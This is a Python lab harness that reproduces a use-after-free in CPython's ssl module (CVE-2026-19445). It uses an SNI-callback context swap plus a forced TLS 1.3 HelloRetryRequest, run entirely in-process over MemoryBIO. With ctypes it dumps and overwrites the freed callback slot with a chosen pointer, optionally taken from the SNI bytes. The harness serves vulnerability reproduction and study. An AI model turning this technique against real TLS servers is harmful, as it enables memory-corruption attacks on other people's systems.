#!/usr/bin/env python3
"""CVE-2026-19445 lab harness: SNI callback context swap + second ClientHello.

Pure in-process TLS over ssl.MemoryBIO: no sockets, no external host, no
certificate chain validation.  The dispatch SSLContext carrying sni_callback
is created in a helper function and dropped after wrap_bio, reproducing the
documented per-connection certificate-selection pattern.  An X25519-only
client against a secp384r1-only server forces TLS 1.3 HelloRetryRequest, so
OpenSSL consults the original SSL_CTX's servername callback on the second
ClientHello, after the Python SSLContext has been deallocated.
"""

import argparse
import ctypes
import gc
import os
import ssl
import sys
import weakref

HERE = os.path.dirname(os.path.abspath(__file__))
CERT = os.path.join(HERE, "cert.pem")
KEY = os.path.join(HERE, "key.pem")
RETAINED = []

# set_sni_cb offset in the 3.14.7 PySSLContext layout on x86_64:
# PyObject_HEAD(16) + ctx(8) + alpn(8) + len/pad(8) = 40.
SET_SNI_CB_OFFSET = 40


def make_server(leaf_ctx, retain, no_hrr):
    dispatch = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    dispatch.load_cert_chain(CERT, KEY)
    if not no_hrr:
        dispatch.set_ecdh_curve("secp384r1")
    calls = []

    def sni_cb(sslobj, server_name, ctx):
        calls.append(server_name)
        # Documented per-hostname certificate selection: switch context and
        # return.  Nothing retains `dispatch` after make_server() returns.
        sslobj.context = leaf_ctx

    dispatch.sni_callback = sni_cb
    sin, sout = ssl.MemoryBIO(), ssl.MemoryBIO()
    server = dispatch.wrap_bio(sin, sout, server_side=True)
    if retain:
        RETAINED.append(dispatch)
    return server, sin, sout, weakref.ref(dispatch), id(dispatch), calls


def pump(client, c_out, server, s_in, s_out, c_in, dispatch_ref,
         stale_addr, pointer, injected, dump_slot=False):
    for _ in range(12):
        for obj, out, peer_in in ((client, c_out, s_in),
                                  (server, s_out, c_in)):
            try:
                obj.do_handshake()
            except ssl.SSLWantReadError:
                pass
            if ((dump_slot or pointer is not None) and not injected[0]
                    and dispatch_ref() is None):
                # First ClientHello has freed the context; second one has not
                # yet reached the stale callback argument.  Dump or place
                # bytes in the freed set_sni_cb slot.  Plain builds only:
                # under ASan the deliberate read/write is itself a UAF.
                slot = stale_addr + SET_SNI_CB_OFFSET
                if dump_slot:
                    print("SLOT_BYTES_BEFORE_SECOND_CH=0x"
                          + ctypes.string_at(slot, 8)[::-1].hex(), flush=True)
                if pointer is None:
                    injected[0] = True
                else:
                    # Peer-chosen value, placed by the harness into the slot.
                    ctypes.memmove(slot, pointer.to_bytes(8, "little"), 8)
                    injected[0] = True
                    print(f"SLOT_WRITE_ADDR={slot:#x}", flush=True)
                    print(f"SLOT_WRITE_VALUE={pointer:#018x}", flush=True)
            if out.pending:
                peer_in.write(out.read())


def main():
    p = argparse.ArgumentParser()
    p.add_argument("--label", default="case")
    p.add_argument("--retain", action="store_true")
    p.add_argument("--no-hrr", action="store_true")
    p.add_argument("--sni", default="localhost")
    p.add_argument("--pointer", type=lambda s: int(s, 0), default=None,
                   help="plain-build only: 64-bit value to place in stale slot")
    p.add_argument("--sni-pointer", action="store_true",
                   help="derive the stale-slot pointer from the SNI's first 8 bytes")
    p.add_argument("--dump-slot", action="store_true",
                   help="plain-build only: read stale slot before second ClientHello")
    args = p.parse_args()
    if args.sni_pointer:
        args.pointer = int.from_bytes(
            args.sni.encode("ascii")[:8].ljust(8, b"A"), "little")
        print(f"POINTER_FROM_SNI={args.pointer:#018x}", flush=True)

    leaf = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    leaf.load_cert_chain(CERT, KEY)
    server, s_in, s_out, dispatch_ref, stale_addr, calls = make_server(
        leaf, args.retain, args.no_hrr
    )
    client_ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    client_ctx.check_hostname = False
    client_ctx.verify_mode = ssl.CERT_NONE
    c_in, c_out = ssl.MemoryBIO(), ssl.MemoryBIO()
    client = client_ctx.wrap_bio(c_in, c_out, server_hostname=args.sni)

    gc.collect()
    print(f"LABEL={args.label}", flush=True)
    print(f"DISPATCH_DEAD_BEFORE_HANDSHAKE={dispatch_ref() is None}", flush=True)
    print(f"STALE_OBJECT_ADDR={stale_addr:#x}", flush=True)
    pump(client, c_out, server, s_in, s_out, c_in, dispatch_ref, stale_addr,
         args.pointer, [False], dump_slot=args.dump_slot)
    client.do_handshake()
    server.do_handshake()
    gc.collect()
    print(f"LABEL={args.label}", flush=True)
    print(f"SNI_CALLS={len(calls)}", flush=True)
    print(f"DISPATCH_DEAD_AFTER_HANDSHAKE={dispatch_ref() is None}", flush=True)
    print(f"SERVER_CONTEXT_IS_LEAF={server.context is leaf}", flush=True)
    print(f"CIPHER={client.cipher()[0]}", flush=True)
    print("HANDSHAKE_OK=True", flush=True)
    return 0


if __name__ == "__main__":
    sys.exit(main())
